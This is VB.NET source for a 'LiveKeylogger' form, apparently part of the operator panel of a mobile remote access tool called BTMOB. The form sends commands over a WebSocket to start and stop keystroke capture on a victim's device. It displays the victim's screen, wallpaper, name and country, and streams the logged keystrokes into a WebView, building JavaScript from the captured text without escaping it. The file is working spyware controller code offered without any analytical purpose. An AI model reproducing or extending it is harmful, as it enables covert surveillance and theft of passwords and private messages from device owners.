Imports System.Net.Sockets
Imports System.Runtime.InteropServices
Imports System.Threading
Imports BTMOB.Form1
Imports Microsoft.Web.WebView2.Core

Public Class LiveKeylogger
    Public Btcli As BTClient
    Public isActivenow As Boolean = True 'first start
    Public ViewReady As Boolean = False 'first start
    <ComVisible(True)>
    Public Class logbridge
        Public mainform As LiveKeylogger
        Sub New(minme As LiveKeylogger)
            mainform = minme
        End Sub

        <DispId(1)>
        Public Function stoplogs()

            Dim tmpthread As New Thread(Sub()
                                            mainform.Invoke(Sub()
                                                                mainform.stopkeloger()
                                                            End Sub)
                                        End Sub)
            tmpthread.IsBackground = True
            tmpthread.Start()
            Return "null"
        End Function
        <DispId(2)>
        Public Function startlogs()

            Dim tmpthread As New Thread(Sub()
                                            mainform.Invoke(Sub()
                                                                mainform.StartKloger()
                                                            End Sub)
                                        End Sub)
            tmpthread.IsBackground = True
            tmpthread.Start()
            Return "null"
        End Function
    End Class
    Sub New()

        ' This call is required by the designer.
        InitializeComponent()

        ' Add any initialization after the InitializeComponent() call.

    End Sub

    Private Async Sub LiveKeylogger_Load(sender As Object, e As EventArgs) Handles MyBase.Load

        Await logview.EnsureCoreWebView2Async()
        Dim navbridge As New logbridge(Me)

        AddHandler logview.CoreWebView2.NavigationCompleted, AddressOf lg_NavigationCompleted
        logview.NavigateToString(My.Resources.livelogs)
        logview.CoreWebView2.AddHostObjectToScript("recHost", navbridge)
        logview.CoreWebView2.Settings.AreDefaultContextMenusEnabled = False
        logview.CoreWebView2.Settings.AreDevToolsEnabled = False

        Me.myico.Image = Btcli.wallpaper
        Me.myscr.Image = Btcli.screen
        Me.mytitle.Text = Keyloggerstr & " | " & Btcli.name & " | " & Btcli.country
        statetimer.Start()
    End Sub
    Private Sub lg_NavigationCompleted(sender As Object, e As CoreWebView2NavigationCompletedEventArgs)
        If e.IsSuccess Then
            ViewReady = True
        End If
    End Sub
    Private Sub statetimer_Tick(sender As Object, e As EventArgs) Handles statetimer.Tick
        Try
            If Btcli.isConnected Then
                Me.myscr.Image = Btcli.screen
                Me.myico.Image = Btcli.wallpaper
                Me.mytitle.Text = Keyloggerstr & " | " & Btcli.name & " | " & Btcli.country

            Else
                Me.myico.Image = My.Resources.no_con
                Me.myscr.Image = Nothing
                Me.mytitle.Text = Keyloggerstr & " | " & BTConst.Disconnectedstr

            End If
        Catch ex As Exception

        End Try
    End Sub

    Private Sub LiveKeylogger_FormClosing(sender As Object, e As FormClosingEventArgs) Handles MyBase.FormClosing
        stoper()
        statetimer.Stop()
    End Sub

    Private Sub stopkeloger()
        If Not isActivenow Then
            Return
        End If
        stoper()
    End Sub

    Private Sub stoper()
        Dim data As New With {
            .subcommand = "V",
           .nstate = "0"
        }
        Dim commandstr As String = FormatCommand("Activitys", data)


        Dim chatData As New Dictionary(Of String, Object) From {
                            {"msg", wrk},
                            {"cmnd", commandstr}
        }
        BTEngine.commands(chatData, Btcli.mobid, Btcli.Serverins.WSClient)

        isActivenow = False

    End Sub

    Private Sub StartKloger()

        If isActivenow Then
            Return
        End If
        Dim data As New With {
            .subcommand = "V",
           .nstate = "1"
        }
        Dim commandstr As String = FormatCommand("Activitys", data)


        Dim chatData As New Dictionary(Of String, Object) From {
                            {"msg", wrk},
                            {"cmnd", commandstr}
        }
        BTEngine.commands(chatData, Btcli.mobid, Btcli.Serverins.WSClient)

        isActivenow = True

    End Sub

    Public Sub printlog(typeevent As String, appname As String, keytext As String)
        Try
            If Not Me.ViewReady Then
                Return
            End If
            If Me.InvokeRequired Then
                Me.Invoke(Sub()
                              printlog(typeevent, appname, keytext)
                          End Sub)

                Exit Sub
            Else
                Dim js = $"addRecord('{typeevent}','{appname}','{keytext}');"
                logview.CoreWebView2.ExecuteScriptAsync(js)

            End If
        Catch ex As Exception

        End Try
    End Sub
End Class